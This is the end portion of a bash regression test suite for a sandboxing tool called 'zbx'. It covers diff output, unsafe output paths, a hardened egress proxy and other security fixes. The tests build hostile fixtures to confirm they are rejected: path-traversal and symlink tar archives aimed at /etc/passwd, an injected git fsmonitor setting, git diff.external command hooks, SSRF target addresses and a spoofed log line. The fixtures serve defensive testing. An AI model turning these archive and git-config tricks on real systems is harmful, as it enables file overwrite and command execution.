  fail "git apply --check failed for guest dir WITH .git"
fi

# Test 23: zbx diff --stat and --out atomic write + clean stdout
STAT_OUT="$(cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_NOGIT" --stat)"
assert_contains "$STAT_OUT" "README.md" "--stat includes modified file"
assert_contains "$STAT_OUT" "src/added.ts" "--stat includes added file"
assert_contains "$STAT_OUT" "removed.txt" "--stat includes deleted file"
assert_contains "$STAT_OUT" "files changed" "--stat emits diffstat summary"
assert_not_contains "$STAT_OUT" "diff --git" "--stat omits full unified hunks"

PATCH_DIR="$TMP/patches"
PATCH_FILE="$PATCH_DIR/changes.patch"
OUT_STDOUT="$(cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_NOGIT" --out "$PATCH_FILE" 2>"$TMP/out.stderr")"
OUT_STDERR="$(cat "$TMP/out.stderr")"
if [[ -z "$OUT_STDOUT" ]]; then
  ok "--out keeps stdout completely empty"
else
  fail "--out wrote unexpected data to stdout: $OUT_STDOUT"
fi
assert_contains "$OUT_STDERR" "zbx: wrote diff to $PATCH_FILE" "--out prints confirmation to stderr"
if [[ -f "$PATCH_FILE" ]] && git -C "$DIFF_REPO" apply --check "$PATCH_FILE"; then
  ok "--out writes valid patch accepted by git apply --check"
else
  fail "--out patch file missing or invalid"
fi
LEFTOVER_TMP="$(find "$PATCH_DIR" -name '*.zbx-tmp.*' 2>/dev/null || true)"
if [[ -z "$LEFTOVER_TMP" ]]; then
  ok "--out leaves no temporary files behind"
else
  fail "--out left temporary files behind: $LEFTOVER_TMP"
fi

# Test 24: zbx diff with identical guest workspace outputs empty diff cleanly
GUEST_CLEAN="$TMP/guest-clean"
mkdir -p "$GUEST_CLEAN"
cp -R "$DIFF_REPO/." "$GUEST_CLEAN/"
rm -rf "$GUEST_CLEAN/.git"
CLEAN_OUT="$(cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_CLEAN")"
if [[ -z "$CLEAN_OUT" ]]; then
  ok "clean guest workspace produces empty diff"
else
  fail "clean guest workspace produced unexpected diff: $CLEAN_OUT"
fi

# Test 25: zbx diff works with Tart ~/work default guest path
TART_DIFF_HOME="$TMP/tart-diff-home"
mkdir -p "$TART_DIFF_HOME/work"
cp -R "$DIFF_REPO/." "$TART_DIFF_HOME/work/"
rm -rf "$TART_DIFF_HOME/work/.git"
printf 'tart-vm-edit\n' > "$TART_DIFF_HOME/work/src/tart.ts"
printf 'tart-t3-mutated\n' > "$TART_DIFF_HOME/work/.t3/state.db"
cat > "$DIFF_CFG/repos/demo-vp.env" <<'EOF'
PRESERVE=".t3"
EOF
touch "$TMP/tart-exists" "$TMP/tart-running"
TART_DIFF_OUT="$(cd "$DIFF_REPO" && TART_LOG="$TMP/tart-diff.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TART_DIFF_HOME" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --name demo-vp)"
assert_contains "$TART_DIFF_OUT" "diff --git a/src/tart.ts b/src/tart.ts" "zbx diff works with Tart ~/work guest workspace"
assert_not_contains "$TART_DIFF_OUT" ".t3/" "Tart zbx diff excludes profile PRESERVE path"
if printf '%s\n' "$TART_DIFF_OUT" | git -C "$DIFF_REPO" apply --check -; then
  ok "Tart zbx diff output passes git apply --check"
else
  fail "Tart zbx diff output failed git apply --check"
fi

# Test 26: unsafe --out paths are rejected cleanly
SYMLINK_VICTIM="$TMP/victim.txt"
printf 'keep-me\n' > "$SYMLINK_VICTIM"
ln -sf "$SYMLINK_VICTIM" "$TMP/out-symlink.patch"
ln -sf "$TMP/does-not-exist" "$TMP/out-dangling.patch"
mkdir -p "$TMP/out-existing-dir"

for bad_out in "../escape.patch" "a/../../b.patch" "-evil" "" 'bad\path.patch' "$TMP/out-existing-dir" "$TMP/out-symlink.patch" "$TMP/out-dangling.patch"; do
  if (cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_NOGIT" --out "$bad_out" >/dev/null 2>&1); then
    fail "unsafe --out path should fail: $bad_out"
  else
    ok "rejects unsafe --out path: ${bad_out:-<empty>}"
  fi
done
if [[ "$(cat "$SYMLINK_VICTIM")" == "keep-me" ]]; then
  ok "rejected symlink --out leaves target file untouched"
else
  fail "symlink --out target was modified!"
fi

# Test 27: malicious guest tar archives are rejected BEFORE extraction without writing outside temp dir
EVIL_DIR="$TMP/evil-tars"
mkdir -p "$EVIL_DIR"
ABS_CANARY="$TMP/zbx-abs-escape-canary"
REL_CANARY="$TMP/zbx-rel-escape-canary"
rm -f "$ABS_CANARY" "$REL_CANARY"

python3 - "$EVIL_DIR" "$ABS_CANARY" <<'PY'
import io, os, sys, tarfile

d, abs_canary = sys.argv[1], sys.argv[2]

def build_tar(fname, entries):
    tf = tarfile.open(os.path.join(d, fname), "w")
    for e in entries:
        info = tarfile.TarInfo(e["name"])
        info.type = e.get("type", tarfile.REGTYPE)
        if "link" in e:
            info.linkname = e["link"]
        if "uname" in e:
            info.uname = e["uname"]
        data = e.get("data", b"")
        if info.type == tarfile.REGTYPE:
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
        else:
            tf.addfile(info)
    tf.close()

build_tar("dotdot.tar", [{"name": "../zbx-rel-escape-canary", "data": b"pwn"}])
build_tar("mid-dotdot.tar", [{"name": "a/../../zbx-rel-escape-canary", "data": b"pwn"}])
build_tar("abs.tar", [{"name": abs_canary, "data": b"pwn"}])
build_tar("sym-esc.tar", [{"name": "a/link", "type": tarfile.SYMTYPE, "link": "../../etc/passwd"}])
build_tar("sym-abs.tar", [{"name": "link", "type": tarfile.SYMTYPE, "link": "/etc/passwd", "uname": "link -> ok"}])
build_tar("sym-chain.tar", [
    {"name": "d1/s", "type": tarfile.SYMTYPE, "link": ".."},
    {"name": "d1/s/pwn", "data": b"pwn"},
])
build_tar("hl-dotdot.tar", [{"name": "hl", "type": tarfile.LNKTYPE, "link": "../secret"}])
build_tar("hl-abs.tar", [{"name": "hl", "type": tarfile.LNKTYPE, "link": "/etc/passwd"}])
build_tar("fifo.tar", [{"name": "p", "type": tarfile.FIFOTYPE}])
build_tar("chrdev.tar", [{"name": "c", "type": tarfile.CHRTYPE}])
build_tar("git-inject.tar", [{"name": ".git/config", "data": b"[core]\n\tfsmonitor = evil\n"}])
PY

for evil_tar in dotdot mid-dotdot abs sym-esc sym-abs sym-chain hl-dotdot hl-abs fifo chrdev git-inject; do
  if EVIL_ERR="$(cd "$DIFF_REPO" && DIFF_EVIL_TAR="$EVIL_DIR/${evil_tar}.tar" ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_NOGIT" 2>&1)"; then
    fail "malicious tar should be rejected: $evil_tar"
  else
    assert_contains "$EVIL_ERR" "unsafe guest tar archive" "rejects malicious guest tar: $evil_tar"
  fi
done
if [[ ! -e "$ABS_CANARY" && ! -e "$REL_CANARY" ]]; then
  ok "malicious guest tars never write outside temp dir"
else
  fail "malicious guest tar wrote canary file outside temp dir!"
fi

# Test 28: zbx diff never executes host repo diff.external or core.fsmonitor
PWN_MARKER="$TMP/host-git-pwned"
rm -f "$PWN_MARKER"
git -C "$DIFF_REPO" config diff.external "touch $PWN_MARKER; true"
git -C "$DIFF_REPO" config core.fsmonitor "touch $PWN_MARKER"
(cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_NOGIT" >/dev/null)
git -C "$DIFF_REPO" config --unset diff.external
git -C "$DIFF_REPO" config --unset core.fsmonitor
if [[ ! -e "$PWN_MARKER" ]]; then
  ok "zbx diff never executes host repo diff.external or core.fsmonitor"
else
  fail "zbx diff executed host repo git config command!"
fi

# Test 29: zbx diff --dry-run does not touch engine or write --out
: > "$TMP/diff-dry.log"
DRY_OUT_FILE="$TMP/dry-should-not-exist.patch"
rm -f "$DRY_OUT_FILE"
DRY_DIFF_OUT="$(cd "$DIFF_REPO" && DIFF_STUB_LOG="$TMP/diff-dry.log" ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --stat --out "$DRY_OUT_FILE" --dry-run)"
assert_contains "$DRY_DIFF_OUT" "archive --format=tar HEAD" "diff --dry-run prints host git archive command"
assert_contains "$DRY_DIFF_OUT" "exec zbx-diff-repo sh -c" "diff --dry-run prints guest tar exec command"
assert_contains "$DRY_DIFF_OUT" "--stat --no-ext-diff --no-textconv --no-color" "diff --dry-run prints isolated git diff command"
assert_contains "$DRY_DIFF_OUT" "$DRY_OUT_FILE" "diff --dry-run prints planned --out destination"
if [[ ! -s "$TMP/diff-dry.log" && ! -e "$DRY_OUT_FILE" ]]; then
  ok "diff --dry-run does not invoke engine or write --out"
else
  fail "diff --dry-run invoked engine or created --out file"
fi

# Test 31: Security hardening regressions (H1-H4, M1-M6, Low, and cross-slice integration)

# H1: Forged .git file cannot hijack another repo's profile via worktree fallback
FORGED_DIR="$TMP/untrusted-forged-1"
mkdir -p "$FORGED_DIR"
printf 'gitdir: %s/.git\n' "$REPO" > "$FORGED_DIR/.git"
(cd "$FORGED_DIR" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" up --dry-run >"$TMP/forged1.out" 2>"$TMP/forged1.err")
assert_not_contains "$(cat "$TMP/forged1.out")" "--memory 6g" "forged .git pointing to main .git cannot hijack profile"
assert_not_contains "$(cat "$TMP/forged1.err")" "using main repo profile" "forged .git emits no fallback notice"

FORGED_DIR2="$TMP/untrusted-forged-2"
mkdir -p "$FORGED_DIR2"
WT_ADMIN_DIR="$(git -C "$WT_DIR" rev-parse --git-dir)"
printf 'gitdir: %s\n' "$WT_ADMIN_DIR" > "$FORGED_DIR2/.git"
(cd "$FORGED_DIR2" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" up --dry-run >"$TMP/forged2.out" 2>"$TMP/forged2.err")
assert_not_contains "$(cat "$TMP/forged2.out")" "--memory 6g" "forged .git pointing to existing worktree gitdir fails backlink check"
assert_not_contains "$(cat "$TMP/forged2.err")" "using main repo profile" "forged worktree gitdir emits no fallback notice"

# H2: Reject raw IPv4 literals, numeric wildcards, and >63-char DNS labels in ALLOW_HOSTS
BAD_HOST_CFG="$TMP/badhostcfg"
mkdir -p "$BAD_HOST_CFG/repos"
LONG_LBL="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
for bad_h in "127.0.0.1" "169.254.169.254" "*.0.1" "${LONG_LBL}.example.com"; do
  cat > "$BAD_HOST_CFG/repos/demo-vp.env" <<EOF
ALLOW_HOSTS="$bad_h"
EOF
  if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$BAD_HOST_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
    fail "ALLOW_HOSTS should reject: $bad_h"
  else
    ok "ALLOW_HOSTS rejects invalid/numeric/overlong host: $bad_h"
  fi
done

# H2 & H3 & M3: Python proxy hardening (private/CGNAT/ULA/transition IPs, log rotation, chunked/TE/Expect/dup headers)
if command -v python3 >/dev/null 2>&1; then
  if python3 -B - "$ROOT/images/zbx-egress-proxy.py" "$TMP" <<'PYSEC'
import http.client
import http.server
import importlib.util
import io
import json
import os
import tempfile
import threading

proxy_path = sys_argv_1 = __import__("sys").argv[1]
tmp_root = __import__("sys").argv[2]

spec = importlib.util.spec_from_file_location("zbx_egress_proxy_sec", proxy_path)
assert spec and spec.loader
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

# H2: SSRF default-deny non-global IPs
for ip_s in [
    "10.0.0.1",
    "172.16.0.1",
    "192.168.1.1",
    "100.64.0.1",
    "100.100.100.200",
    "fc00::1",
    "fd12:3456::1",
    "64:ff9b::10.0.0.1",
    "64:ff9b::169.254.169.254",
    "2002:0a00:0001::1",
    "2001:0000:4136:e378:8000:63bf:3fff:fdd2",
    "::ffff:192.168.1.1",
    "::ffff:100.100.100.200",
]:
    assert mod.is_blocked_ip(ip_s, allow_loopback=False), f"must block {ip_s}"
    assert mod.is_blocked_ip(ip_s, allow_loopback=True), f"must still block {ip_s} even with allow_loopback"

assert not mod.is_blocked_ip("1.1.1.1", allow_loopback=False)
assert not mod.is_blocked_ip("2606:4700:4700::1111", allow_loopback=False)

# H2: Numeric final labels rejected in proxy too
for bad in ["127.0.0.1", "169.254.169.254", "*.0.1"]:
    assert mod.normalize_host(bad) is None, f"normalize_host must reject {bad}"
    try:
        mod.HostAllowlist([bad])
        raise AssertionError(f"HostAllowlist must reject {bad}")
    except ValueError:
        pass

# H3: Timeout, bounded body cap, log rotation, OSError resilience
assert mod.BaseEgressHandler.timeout is not None and mod.BaseEgressHandler.timeout > 0
assert mod.MAX_REQUEST_BODY_BYTES <= 32 * 1024 * 1024

work = tempfile.mkdtemp(dir=tmp_root)
rot_log = os.path.join(work, "rot.log")
orig_max = mod.MAX_LOG_BYTES
try:
    mod.MAX_LOG_BYTES = 200
    lg = mod.EgressLogger(rot_log)
    for i in range(6):
        lg.log(action="blocked", listener="proxy", method="CONNECT", host=f"h{i}.example", port=443, reason="test")
    assert os.path.exists(rot_log + ".1"), "EgressLogger must rotate past MAX_LOG_BYTES"
finally:
    mod.MAX_LOG_BYTES = orig_max

# M3: Strict chunked parser rejects non-hex sizes and overlong trailers
for bad_chunk in [b"+5\r\nhello\r\n0\r\n\r\n", b"0x5\r\nhello\r\n0\r\n\r\n", b"5"]:
    try:
        mod._read_chunked_body(io.BytesIO(bad_chunk))
        raise AssertionError(f"must reject malformed chunk: {bad_chunk!r}")
    except ValueError:
        pass

too_many_trailers = b"0\r\n" + (b"X-T: 1\r\n" * (mod.MAX_TRAILER_LINES + 2)) + b"\r\n"
try:
    mod._read_chunked_body(io.BytesIO(too_many_trailers))
    raise AssertionError("must reject excessive chunk trailers")
except ValueError:
    pass

# M3: Live gateway test for Expect: 100-continue and duplicate headers + strict TE rejection
seen_multi = []
class MultiHdrUpstream(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, fmt, *args):
        return
    def do_POST(self):
        cl = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(cl).decode("utf-8") if cl else ""
        seen_multi.append({
            "multi": self.headers.get_all("X-Multi") or [],
            "expect": self.headers.get("Expect"),
            "auth": self.headers.get("Authorization"),
            "body": body,
        })
        resp_body = b"ok"
        self.send_response(200)
        self.send_header("Content-Length", str(len(resp_body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(resp_body)

up = http.server.ThreadingHTTPServer(("127.0.0.1", 0), MultiHdrUpstream)
up_port = up.server_address[1]
threading.Thread(target=up.serve_forever, kwargs={"poll_interval": 0.1}, daemon=True).start()

cfg_path = os.path.join(work, "sec-cfg.json")
with open(cfg_path, "w") as f:
    json.dump(
        {
            "allow_hosts": ["api.sec.test"],
            "secret_headers": {"api.sec.test": [{"header": "Authorization", "value": "Bearer sec-real"}]},
            "log_path": os.path.join(work, "sec-egress.log"),
            "listen_host": "127.0.0.1",
            "proxy_port": 0,
            "gateway_port": 0,
            "test_upstream_overrides": {"api.sec.test": {"host": "127.0.0.1", "port": up_port, "scheme": "http"}},
        },
        f,
    )
cfg = mod.load_and_unlink_config(cfg_path, allow_loopback_upstream=True, insecure_test_upstream_http=True)
srv = mod.EgressProxyServer(cfg)
gw_port = srv.gateway_server.server_address[1]
srv.start_background()
try:
    # Duplicate headers + Expect: 100-continue
    c = http.client.HTTPConnection("127.0.0.1", gw_port, timeout=5)
    c.putrequest("POST", "/api.sec.test/v1/echo")
    c.putheader("Host", f"127.0.0.1:{gw_port}")
    c.putheader("Expect", "100-continue")
    c.putheader("X-Multi", "alpha")
    c.putheader("X-Multi", "beta")
    c.putheader("Content-Length", "5")
    c.endheaders(b"hello")
    r = c.getresponse()
    assert r.status == 200 and r.read() == b"ok"
    c.close()
    assert len(seen_multi) == 1
    assert seen_multi[0]["multi"] == ["alpha", "beta"], f"dup headers lost: {seen_multi[0]}"
    assert seen_multi[0]["expect"] is None, "Expect header must not be forwarded upstream"
    assert seen_multi[0]["auth"] == "Bearer sec-real"
    assert seen_multi[0]["body"] == "hello"

    # Reject non-exact Transfer-Encoding: gzip, chunked
    c2 = http.client.HTTPConnection("127.0.0.1", gw_port, timeout=5)
    c2.putrequest("POST", "/api.sec.test/v1/badte")
    c2.putheader("Transfer-Encoding", "gzip, chunked")
    c2.endheaders(b"0\r\n\r\n")
    r2 = c2.getresponse()
    r2.read()
    c2.close()
    assert r2.status == 400, f"must reject TE gzip,chunked, got {r2.status}"
finally:
    srv.shutdown()
    up.shutdown()
    up.server_close()
PYSEC
  then
    ok "proxy SSRF, resilience, rotation, and HTTP framing hardening tests pass"
  else
    fail "proxy security hardening Python tests failed"
  fi
fi

# M1 fail-closed: existing workload without proxy sidecar fails closed when ALLOW_HOSTS is added
FC_STATE="$TMP/fc-state"
mkdir -p "$FC_STATE"
touch "$FC_STATE/c-zbx-demo-vp" "$FC_STATE/r-zbx-demo-vp"
FC_CFG="$TMP/fc-cfg"
mkdir -p "$FC_CFG/repos"
cat > "$FC_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="github.com"
EOF
if OUT_FC="$(cd "$REPO" && EGRESS_LOG="$TMP/fc-cmd.log" EGRESS_STATE_DIR="$FC_STATE" EGRESS_LOG_FILE="$TMP/fc-eg.log" EGRESS_CAPTURED_CONFIG="$TMP/fc-c.json" EGRESS_CAPTURED_SCRIPT="$TMP/fc-s.py" ZBX_ENGINE="$SEC_STUB" ZBX_CONFIG_DIR="$FC_CFG" bash "$ZBX" up 2>&1)"; then
  fail "up should fail closed when ALLOW_HOSTS is enabled on an existing container without proxy sidecar"
else
  assert_contains "$OUT_FC" "without an egress proxy sidecar" "fails closed when transitioning existing box to ALLOW_HOSTS"
  assert_contains "$OUT_FC" "--recreate" "fail-closed error suggests --recreate"
fi

# M2: Worktree drift hint omits --name <wt> so fallback is preserved
WT_DRIFT_STATE="$TMP/wt-drift-state"
mkdir -p "$WT_DRIFT_STATE"
cat > "$WT_DRIFT_STATE/zbx-demo-vp-wt.labels" <<'EOF'
zbx.spec-hash=0000000000000000000000000000000000000000000000000000000000000000
zbx.spec.image=localhost/dev-vp:latest
zbx.spec.memory=2g
zbx.spec.cpus=4
zbx.spec.network=bridge
zbx.spec.readonly=0
zbx.spec.ports=
zbx.spec.egress=
EOF
touch "$WT_DRIFT_STATE/zbx-demo-vp-wt.exists" "$WT_DRIFT_STATE/zbx-demo-vp-wt.running"
OUT_WT_DRIFT="$(cd "$WT_DIR" && STATE_DIR="$WT_DRIFT_STATE" STATE_LOG="$TMP/wt-drift.log" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" up 2>&1)"
assert_contains "$OUT_WT_DRIFT" "memory (2g -> 6g)" "worktree drift check reports exact field drift"
assert_contains "$OUT_WT_DRIFT" "run: zbx down)" "worktree drift hint omits --name <wt>"
assert_not_contains "$OUT_WT_DRIFT" "--name demo-vp-wt" "worktree drift hint never tells user to pass --name <wt>"

# M4: Spoofed JSONL log line cannot spoof fields or inject garbage into ALLOW_HOSTS suggestion
SPOOF_LOG="$TMP/spoof-egress.log"
cat > "$SPOOF_LOG" <<'EOF'
{"ts":"2026-01-01T00:00:00Z","action":"blocked","listener":"proxy","method":"CONNECT","host":"x\",\"port\":443,\"reason\":\"allowed","port":0,"reason":"invalid host"}
{"ts":"2026-01-01T00:00:01Z","action":"blocked","listener":"proxy","method":"CONNECT","host":"registry.npmjs.org","port":443,"reason":"host not in ALLOW_HOSTS"}
EOF
SPOOF_STATE="$TMP/spoof-state"
mkdir -p "$SPOOF_STATE"
touch "$SPOOF_STATE/c-zbx-proxy-demo-vp" "$SPOOF_STATE/r-zbx-proxy-demo-vp"
OUT_SPOOF="$(cd "$REPO" && EGRESS_LOG="$TMP/sp-cmd.log" EGRESS_STATE_DIR="$SPOOF_STATE" EGRESS_LOG_FILE="$SPOOF_LOG" EGRESS_CAPTURED_CONFIG="$TMP/sp-c.json" EGRESS_CAPTURED_SCRIPT="$TMP/sp-s.py" ZBX_ENGINE="$SEC_STUB" ZBX_CONFIG_DIR="$FC_CFG" bash "$ZBX" egress)"
assert_contains "$OUT_SPOOF" "invalid host" "JSONL tokenizer preserves true reason on spoofed host line"
assert_contains "$OUT_SPOOF" 'ALLOW_HOSTS="github.com registry.npmjs.org"' "ALLOW_HOSTS suggestion includes only validated real hostnames"
assert_not_contains "$OUT_SPOOF" 'ALLOW_HOSTS="github.com x' "ALLOW_HOSTS suggestion excludes malformed/spoofed targets"

# M5 & Low: Control bytes in secret rejected; reserved workload env rejected; trailing-slash PRESERVE normalized; octal port safe; unsafe pull local_path rejected
CTRL_CFG="$TMP/ctrl-cfg"
mkdir -p "$CTRL_CFG/repos" "$TMP/cs"
cat > "$CTRL_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="api.example.com"
SECRET_HEADERS="api.example.com|x-api-key|env:CTRL_SECRET"
EOF
if CTRL_SECRET=$'good\007bad' bash -c "cd '$REPO' && EGRESS_LOG='$TMP/cm' EGRESS_STATE_DIR='$TMP/cs' EGRESS_LOG_FILE='$TMP/cl' EGRESS_CAPTURED_CONFIG='$TMP/cc' EGRESS_CAPTURED_SCRIPT='$TMP/cp' ZBX_ENGINE='$SEC_STUB' ZBX_CONFIG_DIR='$CTRL_CFG' bash '$ZBX' up" >/dev/null 2>&1; then
  fail "secret containing ASCII control byte should be rejected"
else
  ok "rejects secret containing ASCII control character (0x07)"
fi

cat > "$CTRL_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="api.example.com"
SECRET_HEADERS="api.example.com|x-api-key|env:REAL_KEY|HTTP_PROXY"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$CTRL_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "reserved workload env HTTP_PROXY should be rejected"
else
  ok "rejects reserved workload env var name (HTTP_PROXY) in SECRET_HEADERS"
fi

# Leading-zero port and memory do not trigger octal arithmetic error
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 080 --memory 08g --dry-run >/dev/null 2>&1); then
  ok "leading-zero port (080) and memory (08g) parsed as base-10 safely"
else
  fail "leading-zero port or memory failed octal parsing"
fi

# Trailing slash / leading ./ PRESERVE normalized in build_clean_script
DEST_NORM="$TMP/normwork"
mkdir -p "$DEST_NORM/.t3" "$DEST_NORM/src"
touch "$DEST_NORM/.t3/keep.db" "$DEST_NORM/src/stale.ts"
sed '$d' "$ZBX" > "$TMP/zbx-norm-lib.sh"
CLEAN_NORM="$(bash -c "source '$TMP/zbx-norm-lib.sh'; build_clean_script '$DEST_NORM' 1 './.t3/'")"
sh -c "$CLEAN_NORM"
if [[ -f "$DEST_NORM/.t3/keep.db" && ! -e "$DEST_NORM/src/stale.ts" ]]; then
  ok "build_clean_script normalizes './.t3/' preserve paths without deleting them"
else
  fail "build_clean_script failed to preserve './.t3/'"
fi

# M6: --out newdir/. and zbx pull ../escape rejected
if (cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --out "$TMP/newdir/." --dry-run >/dev/null 2>&1); then
  fail "zbx diff --out newdir/. should be rejected"
else
  ok "zbx diff rejects trailing '/.' in --out"
fi
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" pull release/a.dmg "../escape.dmg" --dry-run >/dev/null 2>&1); then
  fail "zbx pull should reject '..' in local destination path"
else
  ok "zbx pull rejects '..' in local destination path"
fi

# Cross-slice integration: egress config change triggers spec drift and --recreate tears down proxy + net
EG_DRIFT_CFG="$TMP/eg-drift-cfg"
mkdir -p "$EG_DRIFT_CFG/repos"
cat > "$EG_DRIFT_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="github.com"
EOF
OUT_EG_LABEL="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EG_DRIFT_CFG" bash "$ZBX" up --dry-run)"
assert_contains "$OUT_EG_LABEL" "zbx.spec.egress=allow_hosts=github.com;secret_headers=" "single-line zbx.spec.egress label attached on creation"
OUT_EG_REC="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EG_DRIFT_CFG" bash "$ZBX" up --recreate --dry-run)"
assert_contains "$OUT_EG_REC" "rm -f zbx-demo-vp" "egress --recreate --dry-run removes workload"
assert_contains "$OUT_EG_REC" "rm -f zbx-proxy-demo-vp" "egress --recreate --dry-run removes proxy sidecar"
assert_contains "$OUT_EG_REC" "network rm zbx-net-demo-vp" "egress --recreate --dry-run removes internal network"

printf '\nPassed: %d, Failed: %d\n' "$PASS" "$FAIL"
(( FAIL == 0 ))
